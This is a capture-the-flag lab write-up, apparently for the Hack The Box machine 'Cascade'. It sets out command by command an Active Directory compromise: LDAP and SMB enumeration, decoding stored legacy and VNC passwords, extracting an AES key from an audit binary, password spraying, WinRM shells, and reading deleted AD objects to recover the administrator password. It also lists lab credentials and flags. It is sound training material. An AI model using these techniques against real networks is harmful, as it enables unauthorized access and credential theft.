# Enumeration

| Property              | Value                  |
| --------------------- | ---------------------- |
| IP                    | 10.10.10.182           |
| OS family             |                        |
| Ports                 | DC ports               |
| Domain                | cascade.local          |
| Computer name         | CASC-DC1.cascade.local |
| Web server            |                        |
| Web server language   |                        |
| Web server frameworks |                        |

## Foothold
Initial enumeration
- Interesting ports: LDAP, SMB

LDAP
- Found interesting info for user Ryan Thompson (`r.thompson`) from `ldapsearch` -> has a field called cascadeLegacyPwd with value `clk0bjVldmE=` -> decoded = `rY4n5eva`
- Interesting group memberships
	- r.thompson is in IT
	- ArkSvc is in 'AD Recycle Bin'  -> members in this group can read deleted AD items
	- Remote Management Users: Steve Smith, ArkSvc
	- Audit Share: Steve Smith
- Interesting users: BackupSvc, ArkSvc, util

SMB
- `Data/IT/Email Archives/Meeting_Notes_June_2018.html` says an old user `TempAdmin` was used for some tasks. Account should now be deleted, but it has the same password as the "normal admin account" -> should use TempAdmin as a term to search through logs
- Find Temp/s.smith/VNC install.reg, which contains a password that is probably used for VNC logins -> `Password"=hex:6b,cf,2a,4b,6e,5a,ca,0f` -> might need to decrypt with `vncpwd` (https://github.com/jeroennijhof/vncpwd)

Commands
```bash
enum4linux-ng -A $ip  # Shows groups and users
nxc ldap $ip --groups
nxc ldap $ip --users  # Many users, including built-in guest user CascGuest
ldapsearch -x -H ldap://$ip -b 'dc=cascade,dc=local'  # Finds all domain info, including cascadeLegacyPwd clk0bjVldmE= for user r.thompson
smbclient  # No guest access

nxc smb $ip -u $user -p $pass --shares  # Audit$, print$, and Data seem interesting
# Went through NETLOGON and SYSVOL and even those have some interesting files
# `recuse on; prompt off; mget *` for each share to get all files
smbclient $user%$pass //$ip/SYSVOL  # Didn't have access to some files
smbclient $user%$pass //$ip/{NETLOGON,print$,Data}  # Data also not much access
rg -i pass
firefox smb_files/Data/IT/Email Archives/Meeting_Notes_June_2018.html
cat 'Data/IT/Temp/s.smith/VNC Install.reg'  # Password"=hex:6b,cf,2a,4b,6e,5a,ca,0f
echo 0x6bcf2a4b6e5aca0f | xxd -r  # Doesn't decode to a readable string

# Try to decode the VNC password
echo 0x6bcf2a4b6e5aca0f | xxd -r > ./cascade_vnc_password
./vncpwd ./cascade_vnc_password  # sT333ve2
nxc smb $ip -u users.txt -p 'sT333ve2' --continue-on-success  # Confirms s.smith pw
nxc smb $ip -u s.smith -p sT333ve2
evil-winrm -i $ip -u $smith -p $smithpw  # Shell and user.txt
```

## Privilege escalation

| Property       | Value |
| -------------- | ----- |
| Internal ports | None  |
| Processes      |       |
| Architecture   | AMD64 |
| Kernel version |       |
| OS name        |       |
| Mounts         |       |
Logged in as `s.smith`
- Re-enum shares
- Try to access the `ArkSvc` or `util` users
- Maybe some exploit with WinDirStat.exe

SMB files
- Still from the `Data` share: ArkAdRecycleBin.log has some info
	- ARK AD RECYCLE BIN MANAGER v1.2.2 is used
	- ArkSvc moved an object to the recycle bin -> seems like a path if we can compromise ArkSvc
- Audit share: found CascAudit.exe -> will try to find secrets, username, etc. with `ILSpy`
	- Also found a database for it -> Audit.db -> it's an `sqlite3` database file
		- Audit.db contains `arksvc:BQO5l5Kj9MdErXx6Q6AGOw==` -> decodes to gibberish
	- Want to find creds or a decryption method in CascAudit.exe

Reverse engineering CascAudit.exe with Avalonia `ILSpy`
- Main method already shows a DB connection
- Password string is decrypted with their custom-written `Crypto.DecryptString` method using the key `c4scadek3y654321`
- Their `Crypto` class also gives us the used IV (`1tdyjCbY1Ix49842`), cipher mode, and whole method
- Write a Pycryptodome AES decryption script to find `w3lc0meFr31nd`

Bloodhound
- `bloodhound-ce-python -d $dom -u $user -p $pass -dc $dom --zip -c All -ns $ip`
- No path from r.thompson or s.smith to Domain Admins

Logged in as `arksvc`
- Bloodhound still no help
- Try exploiting the `AD Recycle Bin` group membership to read deleted AD objects -> `Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *` -> the object for `TempAdmin` has a `cascadeLegacyPwd` entry containing `YmFDVDNyMWFOMDBkbGVz`

Commands
```bash
evil-winrm -i $ip -u s.smith -p sT333ve2
lnkinfo WinDirStat.lnk  # On s.smith's desktop. Maybe some path shenanigans?
icacls "Program Files (x86)/WinDirStat"  # Nothing interesting
smbclient -U $smith%$smithpw //$ip/Audit$  # Obtain CascAudit.exe
rga -i arksvc  # finds arksvc:BQO5l5Kj9MdErXx6Q6AGOw==

# Enumerating Audit.db
sqlite3 Audit.db
.tables
select * from Ldap;  # Finds arksvc:BQO5l5Kj9MdErXx6Q6AGOw==
select * from DeletedUserAudit;  # Finds records of deleted objects -> can probably read them as ArkSvc

# Bloodhound
bloodhound-ce-python -d $dom -u $user -p $pass -dc $dom --zip -c All -ns $ip
bloodhound-cli containers up

# Reverse engineering CascAudit.exe with Avalonia ILSpy finds arksvc:w3lc0meFr31nd
evil-winrm -i $ip -u arksvc -p w3lc0meFr31nd

# Exploit AD Recycle Bin group membership
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *  # Finds TempAdmin:YmFDVDNyMWFOMDBkbGVz
nxc smb $ip -u users.txt -p 'YmFDVDNyMWFOMDBkbGVz'  # No success
nxc smb $ip -u administrator -p 'YmFDVDNyMWFOMDBkbGVz'  # No success
# Restoring deleted AD objects
Get-ADObject -Filter {displayName -eq "tempadmin"} -IncludeDeletedObjects | Restore-ADObject  # Insufficient rights

# Just decode and use the password
echo YmFDVDNyMWFOMDBkbGVz | base64 -d  # baCT3r1aN00dles
nxc smb $ip -u administrator -p baCT3r1aN00dles
evil-winrm -i $ip -u administrator -p baCT3r1aN00dles  # Works!
```

# Data
Users

| Username   | Password               | Hash | Email | Comments                                                                      |
| ---------- | ---------------------- | ---- | ----- | ----------------------------------------------------------------------------- |
| r.thompson | `rY4n5eva`             |      |       | cascadeLegacyPwd = `clk0bjVldmE=`                                             |
| s.smith    | `sT333ve2`             |      |       |                                                                               |
| ArkSvc     | `w3lc0meFr31nd`        |      |       | Base64-encoded and encrypted password in Audit.db =`BQO5l5Kj9MdErXx6Q6AGOw==` |
|            | `YmFDVDNyMWFOMDBkbGVz` |      |       |                                                                               |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | 94d6613fa9433623470343c2ae8708c9 |
| -------- | -------------------------------- |
| root.txt | 446dc4e316f88cb233a6f529d609d6a2 |
# Lessons learned
Misc
- TODO: write script to find unknown/uncommon LDAP/AD object attributes in an LDAP dump file -> maybe create whitelist based on attribute keys seen so far -> wrote `ldapfieldenum`
- TODO: write alias or script to easily retrieve all files from an SMB share
	- `smbget --recursive -U $creds smb://$ip/$share` might actually work
- Read LNK files on Linux with `lnkinfo` from `sudo apt install liblnk-utils`
- Connect to any database with `DBeaver` or VS Code extension "Database Client": `ext install cweijan.vscode-database-client2` in VS Code to install
	- Or VS Code DBeaver alternative extension: `ext install LinJun.dbeaver-support`
